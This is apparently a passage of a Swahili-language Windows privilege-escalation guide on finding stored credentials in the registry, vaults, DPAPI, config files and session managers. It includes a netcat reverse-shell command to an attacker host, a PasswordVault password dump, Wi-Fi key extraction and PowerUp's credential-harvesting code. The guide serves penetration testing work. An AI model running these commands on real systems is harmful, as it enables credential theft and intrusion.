reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Chukulia `DefaultUserName` na `DefaultDomainName` kama muktadha wa akaunti, si vitambulisho vya kuingia. Thamani isiyo tupu ya `DefaultPassword` au `AltDefaultPassword` ni ugunduzi wa nenosiri la maandishi wazi kwenye sajili. Ikiwa `AutoAdminLogon=1` lakini hakuna nenosiri la maandishi wazi linaloweza kusomeka, hilo ni dokezo tu: [Sysinternals Autologon inaweza kuhifadhi nenosiri kama siri ya LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), na usomaji wa kawaida wa sajili hauwezi kuthibitisha kama siri hiyo ipo au inaweza kupatikana. Kagua ruhusa za ufikiaji na usanidi halisi wa kuingia kabla ya kuripoti kufichuliwa kwa kitambulisho cha kuingia.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Kidhibiti cha vitambulisho / hifadhi salama ya Windows

Kutoka [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Hifadhi salama ya Windows huhifadhi vitambulisho vya kuingia vya seva, tovuti na programu nyingine ambavyo **Windows** inaweza kutumia ili **kuingiza watumiaji kiotomatiki**. Mwanzoni, inaweza kuonekana kana kwamba watumiaji wanaweza kuhifadhi vitambulisho vya kuingia vya tovuti kama Facebook, Twitter au Gmail na vivinjari viingie kiotomatiki, lakini sivyo inavyofanya kazi.

Hifadhi salama ya Windows huhifadhi vitambulisho vya kuingia ambavyo Windows inaweza kutumia kuwaingiza watumiaji kiotomatiki, yaani programu yoyote ya **Windows inayohitaji vitambulisho vya kuingia ili kufikia rasilimali** (seva au tovuti) **inaweza kutumia Kidhibiti hiki cha Vitambulisho** na Hifadhi salama ya Windows, kisha kutumia vitambulisho vilivyotolewa badala ya watumiaji kuingiza jina la mtumiaji na nenosiri kila mara.

Isipokuwa programu ziwasiliane na Kidhibiti cha Vitambulisho, sidhani kama zinaweza kutumia vitambulisho vya kuingia vya rasilimali fulani. Kwa hiyo, ikiwa programu yako inataka kutumia hifadhi salama, inapaswa kwa namna fulani **kuwasiliana na kidhibiti cha vitambulisho na kuomba vitambulisho vya kuingia vya rasilimali hiyo** kutoka kwenye hifadhi salama chaguomsingi.

Tumia `cmdkey` kuorodhesha vitambulisho vya kuingia vilivyohifadhiwa kwenye mashine.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Kisha unaweza kutumia `runas` pamoja na chaguo la `/savecred` ili kutumia vitambulisho vilivyohifadhiwa. Mfano ufuatao unaita programu inayoweza kutekelezwa ya mbali kupitia kishiriki cha SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Kutumia `runas` pamoja na seti ya vitambulisho vya kuingia vilivyotolewa.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Kumbuka kwamba mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), au kutoka [moduli ya Empire Powershells](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Kifungio cha Kitambulisho

Programu za kisasa za Windows UWP, Microsoft Edge, na huduma za kisasa za mfumo huhifadhi tokeni za uthibitishaji na nywila za maandishi wazi ndani ya `PasswordVault` ya Universal Windows Platform (UWP) (pia huonyeshwa kama `Web Credentials` katika `vaultcmd`). Hifadhi hii hutenganishwa kwa kila kipindi na inaweza kusimbuliwa moja kwa moja bila haki za msimamizi au `SeDebugPrivilege`.

Tekeleza amri hii ya PowerShell ndani ya kipindi amilifu cha mtumiaji ili kutoa na kusimbua papo hapo majina yote ya watumiaji yaliyohifadhiwa na nywila za maandishi wazi:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**Kiolesura cha Programu cha Ulinzi wa Data (DPAPI)** hutoa njia ya usimbaji fiche linganifu wa data, inayotumika hasa katika mfumo endeshi wa Windows kwa usimbaji fiche linganifu wa funguo za faragha zisizolingana. Usimbaji fiche huu hutumia siri ya mtumiaji au mfumo ili kuongeza kwa kiasi kikubwa entropia.

**DPAPI huwezesha usimbaji fiche wa funguo kwa kutumia ufunguo linganifu unaotokana na siri za kuingia za mtumiaji**. Katika hali zinazohusisha usimbaji fiche wa mfumo, hutumia siri za uthibitishaji wa kikoa za mfumo.

Funguo za RSA za mtumiaji zilizosimbwa kwa kutumia DPAPI huhifadhiwa katika saraka ya `%APPDATA%\Microsoft\Protect\{SID}`, ambapo `{SID}` inawakilisha [Kitambulisho cha Usalama](https://en.wikipedia.org/wiki/Security_Identifier) cha mtumiaji. **Ufunguo wa DPAPI, uliohifadhiwa pamoja na ufunguo mkuu unaolinda funguo za faragha za mtumiaji katika faili hiyohiyo**, kwa kawaida huwa na baiti 64 za data nasibu. (Ni muhimu kutambua kwamba ufikiaji wa saraka hii umezuiwa, hivyo haiwezekani kuorodhesha yaliyomo kwa kutumia amri ya `dir` katika CMD, ingawa yanaweza kuorodheshwa kupitia PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Unaweza kutumia **moduli ya mimikatz** `dpapi::masterkey` pamoja na hoja zinazofaa (`/pvk` au `/rpc`) ili kuisimbua.

**Faili za vitambulisho zinazolindwa na nenosiri kuu** kwa kawaida hupatikana katika:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Unaweza kutumia **moduli ya mimikatz** `dpapi::cred` pamoja na `/masterkey` inayofaa ili kusimbua.\
Unaweza **kutoa DPAPI nyingi za** **funguo kuu** kutoka **kwenye kumbukumbu** kwa kutumia moduli ya `sekurlsa::dpapi` (ikiwa una haki za root).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Vitambulisho vya PowerShell

**Vitambulisho vya PowerShell** hutumiwa mara nyingi kwa **uandishi wa hati** na kazi za uotomatiki kama njia rahisi ya kuhifadhi vitambulisho vilivyosimbwa kwa njia fiche. Vitambulisho hulindwa kwa kutumia **DPAPI**, ambayo kwa kawaida humaanisha kwamba vinaweza kusimbuliwa na mtumiaji yuleyule tu kwenye kompyuta ileile vilipoundiwa.

Kitambulisho kilichohamishwa kinaweza kuwa na jina lolote la faili au njia ya `.xml`. Hati au orodha ya faili inapoelekeza kwenye faili kama hiyo, bainisha saraka halisi ya wasifu wa akaunti badala ya kudhani ni `C:\Users`: [Windows inaweza kuweka wasifu mahali pengine](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Faili inayosomeka ni kidokezo tu; [Windows `Export-Clixml` huunganisha kitambulisho kilichosimbwa kwa fiche na mtumiaji na kompyuta iliyokihamisha](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), na akaunti yoyote iliyopatikana lazima iwe na haki halali tofauti kwenye huduma iliyokusudiwa. Kagua njia na ACL kwanza, bila kuchapisha thamani zilizosimbwa kwa fiche au zilizo wazi wakati wa uorodheshaji wa kawaida.

Ili **kusimbua** kitambulisho cha PS kutoka kwenye faili iliyokihifadhi, unaweza kufanya hivi:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Miunganisho ya RDP Iliyohifadhiwa

Unaweza kuzipata kwenye `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
na katika `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Amri Zilizotekelezwa Hivi Karibuni

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Kidhibiti cha Vitambulisho vya Eneo-kazi la Mbali**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Tumia moduli ya `dpapi::rdg` ya **Mimikatz** pamoja na `/masterkey` inayofaa ili **kusimbua faili zozote za .rdg**\
Unaweza **kutoa funguo kuu nyingi za DPAPI** kutoka kwenye kumbukumbu ukitumia moduli ya Mimikatz `sekurlsa::dpapi`

**mRemoteNG hutumia hifadhi tofauti ya miunganisho.** Kagua XML inayosomeka chini ya `%APPDATA%\mRemoteNG` na katika folda ya Hati za Mtumiaji, ikijumuisha faili zenye majina ya kawaida kama `config.xml`. Tambua muundo wa miunganisho na sifa za `Password` zilizosimbwa kabla ya kuchukulia faili ya XML kuwa kidokezo cha kupata kitambulisho. Thamani iliyohifadhiwa si nenosiri la DPAPI/RDCMan; urejeshaji hutegemea mipangilio ya usimbaji fiche ya faili na iwapo nenosiri kuu maalum lilitumika. Epuka kuchapisha thamani zilizosimbwa unapochunguza faili nyingi kwa upana.

**Hifadhi za wasifu za Remote Desktop Plus** zinaweza pia kusomeka katika saraka za mtumiaji au folda ya pamoja ya usimamizi. Hifadhi ya zamani ya `profiles.xml` ina maingizo ya `Data/Profile` yenye vipengele vya `ProfileName`, `Password` na `Secure`. Chukulia kipengele cha nenosiri kisicho tupu kuwa kidokezo cha kupata kitambulisho, bila kukichapisha wala kudhani kuwa ni maandishi wazi: [maelezo ya mtengenezaji](https://www.donkz.nl/) yanasema kuwa ulinzi wa wasifu unaweza kuhusishwa na akaunti na kompyuta iliyouunda, au kusanidiwa kwa masharti yasiyo makali sana. Thibitisha chanzo cha faili na masharti ya urejeshaji kabla ya kuitumia.

### <span class="translation-source-anchor" id="sticky-notes"></span>Vidokezo Vinavyonata

Watu mara nyingi hutumia programu ya Sticky Notes kwenye vituo vya kazi vya Windows ili **kuhifadhi manenosiri** na taarifa nyingine, bila kutambua kuwa ni faili ya hifadhidata. Faili hii iko katika `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` na inafaa kutafutwa na kuchunguzwa kila wakati.

Wakati mwingine watu huhifadhi manenosiri na taarifa nyingine katika programu za vidokezo vinavyonata. Programu ya Sticky Notes inayosambazwa na Microsoft kwa kawaida huhifadhi vidokezo katika `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; programu za zamani au tofauti zinaweza kutumia hifadhi nyingine za wasifu wa mtumiaji, ikijumuisha LevelDB. Tambua programu iliyosakinishwa na umbizo la hifadhi kabla ya kuhitimisha kuwa hakuna vidokezo kwa sababu faili ya SQLite haipo.

Ikiwa Sticky Notes inatumia uandishi wa kumbukumbu wa SQLite kabla ya kuandika, nakala ya `plum.sqlite` pekee inaweza kukosa vidokezo vilivyothibitishwa hivi karibuni. Hifadhi `plum.sqlite-wal` inayolingana pamoja na nakala thabiti ya hifadhidata, na ujumuishe `plum.sqlite-shm` inapopatikana; faharasa ya kumbukumbu ya pamoja inaweza kujengwa upya, lakini WAL ni sehemu ya hali endelevu ya hifadhidata. Angalia [hati za SQLite za WAL](https://www.sqlite.org/wal.html). Dokezo lenye jina la akaunti au nenosiri ni kidokezo tu cha kutafuta taarifa za uthibitishaji: thibitisha akaunti, ruhusa za ufikiaji na matumizi ya nenosiri tena kando. Rekodi iliyosimbwa kwa njia fiche kwenye kidhibiti nenosiri pia huhitaji ufunguo wake halisi wa kusimbua na tafsiri mahususi kwa programu kabla haijaweza kuthibitisha kuingia kwa akaunti yenye ruhusa za juu zaidi.

### AppCmd.exe

**Tambua kwamba ili kurejesha manenosiri kutoka AppCmd.exe unahitaji kuwa Msimamizi na kuiendesha katika kiwango cha Uadilifu wa Juu.**\
**AppCmd.exe** iko kwenye saraka ya `%systemroot%\system32\inetsrv\`.\
Ikiwa faili hii ipo, huenda baadhi ya **taarifa za uthibitishaji** zimesanidiwa na zinaweza **kurejeshwa**.

Msimbo huu umetolewa kutoka [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Angalia kama `C:\Windows\CCM\SCClient.exe` ipo.\
Visakinishi **huendeshwa kwa mapendeleo ya SYSTEM**, vingi vinaweza kushambuliwa kupitia **upakiaji pembeni wa DLL (Taarifa kutoka** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Faili na Sajili (Taarifa za uthibitishaji)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Viashiria vya taarifa za uthibitishaji za sajili ya zana za usaidizi

Baadhi ya usakinishaji wa zamani wa usaidizi wa mbali huhifadhi majina ya thamani zinazohusiana na nenosiri chini ya funguo maalum za sajili za programu. Kwa mfano, `SecurityPasswordAES` ya TeamViewer ilitambua nenosiri tuli la kipindi lililosanidiwa katika matoleo yaliyotangulia toleo la 9, kulingana na [maelezo ya muuzaji kuhusu ufunguo wa sajili](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988). Kiashiria cha jina la thamani ni kidokezo tu cha uchunguzi: thibitisha toleo lililosakinishwa, data ya thamani inayosomeka, umbizo na tabia ya sasa ya uthibitishaji kabla ya kutathmini taarifa hizo za uthibitishaji. Kuhama kutoka nenosiri la usaidizi wa mbali hadi akaunti ya Windows yenye ruhusa za juu zaidi kunahitaji pia uthibitisho wa matumizi halisi ya nenosiri hilo tena na ruhusa ya kutumia akaunti hiyo. Usiweke maandishi yaliyosimbwa na manenosiri yaliyorejeshwa kwenye matokeo ya kawaida ya uorodheshaji.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Majedwali ya pamoja yenye laha zilizolindwa

Ikiwa unashuku kuwa kitabu cha kazi cha pamoja kinachosomeka kina data ya akaunti, tofautisha **usimbaji fiche wa faili** na ulinzi wa laha ya kazi au safu wima zilizofichwa. [Microsoft inaeleza](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) kuwa ulinzi wa laha ya kazi hudhibiti uhariri na si kipengele cha usalama; peke yake hauthibitishi kuwa yaliyomo kwenye kitabu cha kazi yamesimbwa kwa njia fiche. Kagua faili zilizoidhinishwa na zinazohusika pekee, na uepuke kuchapisha siri zinazoweza kuwepo wakati wa uorodheshaji mpana. Njia ya `.xlsx` inayosomeka, laha iliyolindwa au safu wima iliyofichwa pekee havithibitishi kuwa taarifa za uthibitishaji zipo au kwamba akaunti yoyote ina ruhusa za juu zaidi; thibitisha data halisi na haki za sasa za akaunti kando.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Mabadiliko yaliyowasilishwa yaliyohifadhiwa na seva ya CI

Seva ya CI inaweza kuhifadhi mabadiliko ya msimbo chanzo yaliyowasilishwa kwenye saraka yake ya data hata baada ya ujenzi kukamilika. [TeamCity inaeleza](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes` kama hifadhi ya mabadiliko ya uendeshaji wa mbali; saraka ya data inaweza kusanidiwa na si lazima iwe chini ya `ProgramData`. Kiraka kinachosomeka kinaweza kuhifadhi marejeleo yaliyoondolewa au kuongezwa ya faili ya kitambulisho, ufunguo wa usimbaji fiche, au hati inayotumia vyote viwili. Kwa mfano, mtiririko wa kazi wa PowerShell wa `ConvertTo-SecureString -Key` huhitaji ufunguo wa AES pamoja na mfuatano uliosimbwa kwa njia fiche; [Microsoft inaeleza](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) kwamba ufunguo hutolewa kando. Kagua kwanza majina ya viraka vinavyoweza kufikiwa pekee, kisha ukague maudhui husika kwa idhini, bila kuchapisha siri katika matokeo ya kawaida ya kuorodhesha. Njia ya kiraka, thamani iliyosimbwa kwa njia fiche, au rejeleo la ufunguo pekee havithibitishi kuwa kuna kitambulisho halali au ufikiaji wa ruhusa za juu zaidi. Zuia ACL za saraka za data na uepuke kuweka siri kwenye mabadiliko ya muundo.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Mzunguko maalum wa kubadilisha nenosiri la msimamizi wa ndani

Programu iliyotengenezwa nyumbani ya kubadilisha manenosiri inaweza kuhifadhi nenosiri lililosimbwa kwa njia fiche la msimamizi wa ndani katika huduma ya ndani, huku ikiweka kitambulisho cha hifadhi yake ya data kwenye faili ya `.env` inayosomeka au kando ya faili ya jozi ya kisasishaji. Kagua pamoja kazi iliyoratibiwa ya kisasishaji, akaunti, ACL za usanidi, kisikilizaji na ruhusa za hifadhi ya data. Hifadhi ya data inayoweza kufikiwa kupitia loopback pekee bado inaweza kufikiwa na mtumiaji wa ndani aliye na kitambulisho halali, lakini uthibitishaji pekee hauthibitishi ruhusa ya kusoma rekodi husika. Ikiwa mbegu ya usimbaji fiche au nyenzo ya ufunguo inaweza kufikiwa kando ya maandishi yaliyosimbwa, kagua jinsi ufunguo unavyotolewa hasa kabla ya kutegemea usimbaji huo. Mbinu inayotoa ufunguo wa AES kwa njia bainifu kutoka kwa mbegu iliyofichuliwa kwa kutumia [`math/rand`](https://pkg.go.dev/math/rand) ya Go haifai kulinda nenosiri hilo; Go inaeleza kuwa kifurushi hicho hakifai kwa nasibu inayohitaji usalama. Thibitisha kuwa nenosiri lolote lililopatikana bado linatumika na ni la akaunti iliyo katika kikundi cha Wasimamizi wa ndani kabla ya kulichukulia kama njia ya kupata ruhusa za juu zaidi. Kazi iliyoratibiwa, njia ya `.env`, au kipande cha data kilichosimbwa kwa njia fiche pekee havithibitishi mojawapo ya masharti hayo. Usiweke manenosiri na nyenzo za ufunguo kwenye matokeo ya kawaida ya kuorodhesha.

Tumia [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) kudhibiti manenosiri ya msimamizi wa ndani. Hifadhi yake inayotumia saraka au Entra pamoja na vidhibiti vya ufikiaji ni tofauti na hifadhi maalum ya data ya ndani; [Majukumu ya Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) pia huamua iwapo mtumiaji wa hifadhi ya data aliyethibitishwa anaweza kusoma faharasa mahususi.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Nyaraka-jalada za programu-jalizi za seva ya Java na matumizi tena ya vitambulisho

Baadhi ya programu-jalizi za seva ya Java husambazwa kama nyaraka-jalada za JAR katika saraka ya `plugins` ya seva. Programu-jalizi maalum inayosomeka inaweza kuwa na usanidi au bytecode yenye kitambulisho cha huduma kilichopachikwa. Kagua nyaraka-jalada hilo tu ikiwa una idhini, na usiweke siri zilizopatikana kwenye matokeo ya kawaida ya kuorodhesha. Njia ya programu-jalizi pekee haithibitishi kuwa siri ipo, na nenosiri la huduma lililopatikana huwezesha tu kupata ruhusa za juu zaidi ikiwa pia ni halali kwa akaunti yenye ruhusa za juu zaidi. Kagua ACL za faili husika na ubadilishe vitambulisho vilivyotumiwa tena kwa siri tofauti. Tazama [mwongozo wa PaperMC wa kusakinisha programu-jalizi](https://docs.papermc.io/paper/adding-plugins/) kwa mpangilio wa saraka na [nyaraka za Oracle za JAR](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) kwa maudhui ya kumbukumbu.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Vitambulisho vya hifadhidata iliyopachikwa ya Openfire

Usakinishaji wa Openfire unaotumia hifadhidata yake iliyopachikwa unaweza kuhifadhi `openfire.script` chini ya `Openfire\embedded-db`. Ikiwa akaunti ya sasa inaweza kuisoma, kagua rekodi za `OFUSER` pamoja na sifa ya `passwordKey`. [Nyaraka za mtoa huduma wa watumiaji](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) wa Openfire zinasema kwamba manenosiri yanaweza kuhifadhiwa kama maandishi ya kawaida au kusimbwa kwa ufunguo uliohifadhiwa katika sifa hiyo. Nenosiri lililorejeshwa lina umuhimu kwa ajili ya kupata mamlaka zaidi ikiwa tu bado linatumika kwa utambulisho wenye mamlaka zaidi; jina la faili pekee halithibitishi ufikiaji wa kusoma wala matumizi tena ya kitambulisho. Njia hiyo ni kidokezo cha orodha ya mali, kwa hiyo usijumuishe maudhui ya hifadhidata wala vitambulisho katika matokeo ya kawaida ya uchunguzi.

Faili tofauti ya `Openfire\conf\openfire.xml` inaweza kufichua milango iliyosanidiwa ya dashibodi ya usimamizi na kiolesura cha kuunganisha, hata wakati hifadhidata ya nje inatumiwa. Kwa kawaida Openfire hufungamanisha dashibodi yake ya usimamizi na loopback; hata hivyo, akaunti ya ndani bado inaweza kufikia anwani hiyo ikiwa kisikilizaji kinafanya kazi. Kagua pamoja kisikilizaji halisi, jukumu la msimamizi lililoidhinishwa, sera ya kupakia programu-jalizi na utambulisho wa huduma ya Openfire. Msimamizi anayeweza kusakinisha programu-jalizi anaweza kusababisha msimbo wa programu-jalizi kutekelezwa katika muktadha wa huduma; hilo linaweza kuwa na mamlaka ya juu sana huduma inapoendeshwa kama LocalSystem. Nenosiri la akaunti linalolingana au njia ya usanidi inayosomeka pekee havithibitishi ufikiaji wa dashibodi ya usimamizi wala utekelezaji wa msimbo. Tazama [mwongozo wa msambazaji wa usakinishaji na usimamizi wa programu-jalizi](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) na [sifa ya API ya kupakia programu-jalizi](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Usanidi wa seva ya usimamizi wa uchunguzi wa kitaalamu

Mipangilio ya seva ya Velociraptor, ambayo kwa kawaida huitwa `server.config.yaml`, inaweza kuwa na `CA.private_key` ya CA ya ndani. Ikiwa mtumiaji mwenye mamlaka ya chini anaweza kusoma ufunguo huo, huenda akaweza kutengeneza cheti cha mteja cha API. Iwapo hili litasababisha mamlaka ya juu zaidi hutegemea majukumu ya watumiaji wa seva, ufikikaji wa API na utambulisho ambao seva au wakala lengwa huendeshwa nao. Usanidi wa mteja una nyenzo tofauti; kuupata hakuthibitishi ufikiaji wa CA ya seva. Baadhi ya mifumo huweka ufunguo binafsi wa CA nje ya mtandao, kwa hiyo usanidi wa seva unaosomeka unaweza pia kukosa ufunguo wa kutia sahihi.

Kwenye seva ya Windows, kagua ACL ya usanidi wa **seva** katika saraka yake ya usakinishaji na nakala zozote za chelezo zilizolindwa. Eneo moja linalowezekana ni `%ProgramFiles%\VelociraptorServer\server.config.yaml`; tumia njia iliyosanidiwa ya huduma ikiwa ni tofauti. Thibitisha kwamba utambulisho wa sasa unaweza kusoma faili na kwamba `CA.private_key` ipo kweli. Epuka kuchapisha ufunguo binafsi kwenye kumbukumbu au matokeo ya uchunguzi. Mtiririko wa kazi wa vendor wa `config api_client` hutumia ufunguo wa CA kutoa cheti cha mteja, lakini jukumu linalotumika upande wa seva pia linahitajika; kuunda au kubadilisha jukumu hilo kunaweza kuhitaji ruhusa ya kuandika kwenye hifadhi ya data au kuwasha upya. Utambulisho wa seva uliopo wenye mamlaka ya juu unaweza kutoa njia hata pale ambapo ruhusa hizo za kuandika hazipatikani. Hoja za API zenye haki za utekelezaji huendeshwa katika muktadha husika wa seva au wakala, ambao unaweza kuwa na mamlaka ya juu sana.

Linda usanidi na nakala rudufu za seva kwa ACL zenye vizuizi vikali, weka ufunguo wa kutia sahihi wa CA nje ya mtandao inapowezekana, na punguza majukumu ya API pamoja na ufikiaji wa kisikilizaji. Tazama [nyaraka za API za Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) na [mwongozo wa usanidi wa usalama](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Vitambulisho vya Putty

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY ni kidhibiti tofauti cha vipindi. Hifadhi yake asilia iliyosimbwa kwa njia fiche inaweza kuwa katika `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, huku nakala rudufu ya kipindi iliyohamishwa inaweza kuitwa `sessions-backup.dat` na kuhifadhiwa kwingineko. [Mwongozo wa uhamishaji wa SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) unasema kwamba uhamishaji husimbwa kwa nenosiri na unaweza kuwa na vipindi, funguo, hati, lebo na mahusiano; [jukwaa lake la usaidizi](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) linabainisha hifadhi asilia. Kagua ruhusa za faili na njia kwanza. Kupata mojawapo ya faili hizi hakufichui nenosiri lake wala kuthibitisha kwamba kitambulisho chochote kilichohifadhiwa bado ni halali au kina mamlaka ya juu zaidi.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Funguo za seva pangishi za SSH za Putty

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Funguo za SSH kwenye sajili

Funguo za faragha za SSH zinaweza kuhifadhiwa ndani ya ufunguo wa sajili `HKCU\Software\OpenSSH\Agent\Keys`, kwa hiyo unapaswa kuangalia ikiwa kuna chochote cha kuvutia humo:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

